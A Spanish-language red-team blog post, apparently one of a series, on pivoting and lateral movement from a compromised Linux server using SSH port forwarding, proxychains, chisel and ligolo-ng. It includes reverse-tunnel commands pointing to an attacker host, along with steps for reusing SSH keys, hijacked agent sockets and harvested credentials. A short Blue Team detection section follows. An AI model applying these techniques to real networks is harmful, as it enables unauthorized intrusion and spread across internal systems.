---
title: "Movimiento Lateral y Pivoting en Redes Linux"
categories: [Ciberseguridad, Red Team]
tags: [Linux, Pivoting, Movimiento Lateral, OpSec]
date: 2026-12-20 21:00
published: true
page_id: 30
---

{% assign _001_shell = site.posts | where: "page_id", 1 | first %}
{% assign _019_servidor_proxy = site.posts | where: "page_id", 19 | first %}
{% assign _026_enum_ofensiva = site.posts | where: "page_id", 26 | first %}
{% assign _027_estabilizacion_shell = site.posts | where: "page_id", 27 | first %}
{% assign _028_escalada_privilegios = site.posts | where: "page_id", 28 | first %}
{% assign _029_persistencia_linux = site.posts | where: "page_id", 29 | first %}
{% assign _031_evasion_deteccion_opsec = site.posts | where: "page_id", 31 | first %}

## Cuando un solo servidor no es el objetivo final

En una intrusión real de **Red Team**, comprometer el primer servidor expuesto (`app-prod-01`) rara vez es el final de la operación. Después de completar la <a href="{{ _026_enum_ofensiva.url }}">enumeración de bajo ruido</a>, estabilizar tu <a href="{{ _027_estabilizacion_shell.url }}">Shell</a>, lograr la <a href="{{ _028_escalada_privilegios.url }}">escalada de privilegios</a> y asegurar la <a href="{{ _029_persistencia_linux.url }}">persistencia</a>, lo habitual es descubrir que **las joyas de la red viven en una subred interna** que no responde directamente desde el exterior.

Ahí entran dos conceptos clave:

* **Movimiento lateral:** desplazarte de un host comprometido hacia otro equipo interno usando credenciales, llaves SSH, tokens o servicios internos.

* **Pivoting:** utilizar el servidor comprometido (*host pivote*) como puente para enrutar tu tráfico de red hacia segmentos internos inaccesibles desde tu máquina atacante.

## Fase 1: Identificar que estás ante una red segmentada

Antes de montar túneles a ciegas, revisa si el host comprometido tiene **doble interfaz de red** (*dual-homed*) o rutas hacia subredes privadas adicionales. *(Las direcciones `203.0.113.10` y `10.10.20.x` se usan como ejemplo ilustrativo de laboratorio.)*

```bash
# Comando: listar interfaces y direcciones IP asignadas
$ ip -br addr show
lo               UNKNOWN        127.0.0.1/8
eth0             UP             203.0.113.10/24
eth1             UP             10.10.20.5/24

# Comando: revisar tabla de rutas y vecinos ARP conocidos
$ ip route show && ip neigh show
default via 203.0.113.1 dev eth0
10.10.20.0/24 dev eth1 proto kernel scope link src 10.10.20.5
10.10.20.15 dev eth1 lladdr 02:42:ac:11:00:02 REACHABLE
```

**Análisis:** El host `app-prod-01` ve tanto la red pública (`eth0`) como la red interna **`10.10.20.0/24`** (`eth1`), donde ya existe comunicación reciente con `10.10.20.15` (posiblemente una base de datos o un panel administrativo).

## Fase 2: Pivoting nativo con SSH Port Forwarding

Si tienes acceso SSH al host pivote, **OpenSSH** es la herramienta más limpia, cifrada y discreta para enrutar tráfico sin subir binarios adicionales al objetivo.

### 1. Local Port Forwarding (`-L`): acceder a un puerto interno puntual

Útil cuando quieres traer un puerto interno (por ejemplo `10.10.20.15:5432` o `127.0.0.1:8085`) hacia tu máquina local:

```bash
# Comando (en tu máquina atacante): mapear el puerto local 9000 hacia el servicio interno
$ ssh -N -L 127.0.0.1:9000:10.10.20.15:5432 usuario@203.0.113.10
```

**Desglose del comando:**

* `-N`: indica que no quieres ejecutar ningún comando ni abrir una shell remota, solo mantener el túnel activo.

* `-L 127.0.0.1:9000:10.10.20.15:5432`: todo lo que envíes a tu puerto local `9000` viajará cifrado por SSH hasta `app-prod-01`, y desde allí se conectará a `10.10.20.15:5432`.

### 2. Dynamic Port Forwarding (`-D`): convertir el pivote en un proxy SOCKS5

Cuando necesitas alcanzar **múltiples IPs y puertos** de la subred `10.10.20.0/24` sin crear un túnel por cada servicio, levanta un <a href="{{ _019_servidor_proxy.url }}">servidor proxy</a> SOCKS5 dinámico:

```bash
# Comando (en tu máquina atacante): crear proxy SOCKS5 en el puerto local 1080
$ ssh -N -D 127.0.0.1:1080 usuario@203.0.113.10
```

Después puedes enrutar herramientas CLI compatibles usando `proxychains4` (configurando `socks5 127.0.0.1 1080` en `/etc/proxychains4.conf`):

```bash
# Comando (en tu máquina atacante): consultar un servicio interno a través del proxy SOCKS5
$ proxychains4 -q curl -sI "http://10.10.20.15:8080/health"
```

**Tip de OpSec:** la bandera `-q` (*quiet*) en `proxychains4` evita llenar tu terminal con líneas de depuración de cada conexión.

**Limitaciones:** `proxychains4` solo redirige aplicaciones compatibles con proxies y no convierte automáticamente cualquier programa en un cliente SOCKS. Algunas aplicaciones resuelven DNS directamente o usan protocolos que no funcionan bien con este enfoque.

### 3. Remote Port Forwarding (`-R`): exponer un servicio interno hacia ti

Útil cuando **no puedes conectarte por SSH desde fuera**, pero el host pivote sí puede iniciar una conexión SSH saliente hacia tu servidor:

```bash
# Comando (en el host pivote): reenviar el puerto interno 8085 al puerto 8085 de tu máquina
$ ssh -N -R 127.0.0.1:8085:127.0.0.1:8085 operador@tu-ip-atacante
```

Este comando solo funciona si el servidor SSH remoto permite `GatewayPorts`/`AllowTcpForwarding`, el firewall permite la conexión saliente y el puerto remoto está disponible. `127.0.0.1` limita el reenvío al propio servidor remoto; para exponerlo a otras interfaces se necesitan permisos adicionales y una configuración explícita.

## Fase 3: Pivoting avanzado sin SSH (`ligolo-ng` y `chisel`)

Cuando no cuentas con credenciales SSH ni puedes usar el binario `ssh` en el pivote, existen herramientas modernas diseñadas específicamente para *tunneling* sobre HTTP/WebSockets o interfaces `TUN`:

* **`chisel`:** crea túneles TCP encapsulados en HTTP/WebSockets y ofrece modo SOCKS5 inverso (`R:socks`). Funciona bien cuando el transporte HTTP permitido atraviesa proxies corporativos o firewalls restrictivos.

```bash
# Comando (en atacante): iniciar servidor chisel esperando túnel inverso
$ ./chisel server -p 8443 --reverse

# Comando (en pivote): conectar y exponer un proxy SOCKS5 hacia la red interna
$ ./chisel client tu-ip-atacante:8443 R:socks
```

* **`ligolo-ng`:** a diferencia de `proxychains`, crea una interfaz virtual `tun` en tu máquina atacante para enrutar tráfico de forma nativa (permitiendo usar `curl`, `nmap` o `ssh` directo contra `10.10.20.15` sin prefijos). La creación de la interfaz y las rutas requiere permisos en el atacante.

**Nota de OpSec:** tanto `chisel` como `ligolo-ng` implican subir binarios externos al host pivote, lo cual genera una huella mayor que un túnel SSH nativo. Evalúa siempre si el entorno cuenta con monitoreo de archivos o EDR antes de desplegarlos.

## Fase 4: Movimiento lateral en Linux (sin fuerza bruta)

Una vez que tienes visibilidad hacia `10.10.20.0/24`, evita lanzar escaneos ruidosos o ataques de diccionario. Prioriza **reutilizar material legítimo encontrado en el pivote**:

* **Llaves SSH internas, `~/.ssh/config` y `SSH Agent Forwarding`:** revisa `~/.ssh/id_rsa`, `~/.ssh/id_ed25519`, el archivo `~/.ssh/config` (donde suelen definirse alias de *hosts* internos, usuarios y rutas de llaves) y cualquier socket `SSH_AUTH_SOCK` activo en `/tmp/ssh-*/agent.*` de sesiones legítimas de administradores. Un agente disponible puede permitir reutilizar una identidad legítima; por eso, desde el lado defensivo debe limitarse el forwarding y protegerse el socket.

* **Reutilización de credenciales:** contraseñas de bases de datos, variables de entorno (`.env`) o archivos de configuración que aparecen en cuentas locales o paneles internos. Su uso debe limitarse al alcance autorizado y validar que las credenciales sean válidas.

* **Ansible / Terraform / Scripts de despliegue:** en servidores de infraestructura, herramientas de automatización suelen contener inventarios, llaves o *tokens* con acceso directo a decenas de nodos internos.

* **Salto en cadena con `ProxyJump` (`-J`):** si tienes credenciales para `10.10.20.15` pero solo es accesible desde `app-prod-01`, puedes saltar en un solo comando sin copiar tus llaves privadas al host intermedio:

```bash
# Comando (en atacante): saltar a través del pivote manteniendo la llave en local
$ ssh -J usuario@203.0.113.10 admin@10.10.20.15
```

## Resumen rápido: Técnica vs. Cuándo usarla

| Técnica | Requisitos | Ventaja principal | Ruido / Riesgo |
| :--- | :--- | :--- | :--- |
| **SSH `-L` (Local)** | Acceso SSH entrante al pivote | Cifrado nativo, ideal para 1 puerto específico | Bajo |
| **SSH `-D` (SOCKS5)** | Acceso SSH entrante al pivote | Acceso flexible a múltiples hosts y puertos | Bajo - Medio |
| **SSH `-J` (`ProxyJump`)** | Acceso SSH a ambos hosts | No deja tu llave privada en el pivote | Muy bajo |
| **`chisel` (`R:socks`)** | Subir binario o tráfico HTTP saliente | Atraviesa firewalls que bloquean SSH | Medio (binario externo) |
| **`ligolo-ng`** | Permisos para interfaz `tun` en atacante | Enrutamiento nativo rápido sin `proxychains` | Medio (binario externo) |

## Huella y mirada defensiva

Para un equipo de **Blue Team**, detectar *pivoting* y movimiento lateral en Linux requiere correlacionar red y procesos:

* **Conexiones SSH atípicas:** sesiones largas sin terminal interactiva (`ssh -N`), redirecciones de puertos hacia segmentos internos o saltos encadenados entre servidores que normalmente no se comunican.

* **Ejecución de binarios de *tunneling*:** procesos inesperados como `chisel`, `ligolo`, `socat` o `ssh` iniciados desde cuentas de servicio (`www-data`) o desde directorios temporales (`/tmp`, `/dev/shm`).

* **Mitigaciones clave:** aplicar microsegmentación estricta entre DMZ y red interna, deshabilitar `AllowTcpForwarding` en `sshd_config` para usuarios que no lo necesiten, monitorear tráfico este-oeste (*east-west*) y evitar el reuso de credenciales y llaves SSH entre servidores.

## Cierre

Dominar el movimiento lateral y el *pivoting* te permite pasar de comprometer un servidor aislado a entender **cómo se conecta realmente toda la infraestructura**. En la siguiente entrada cerraremos este bloque de Linux profundizando en **<a href="{{ _031_evasion_deteccion_opsec.url }}">evasión de detección y OpSec</a>** (`auditd`, EDR y logs).
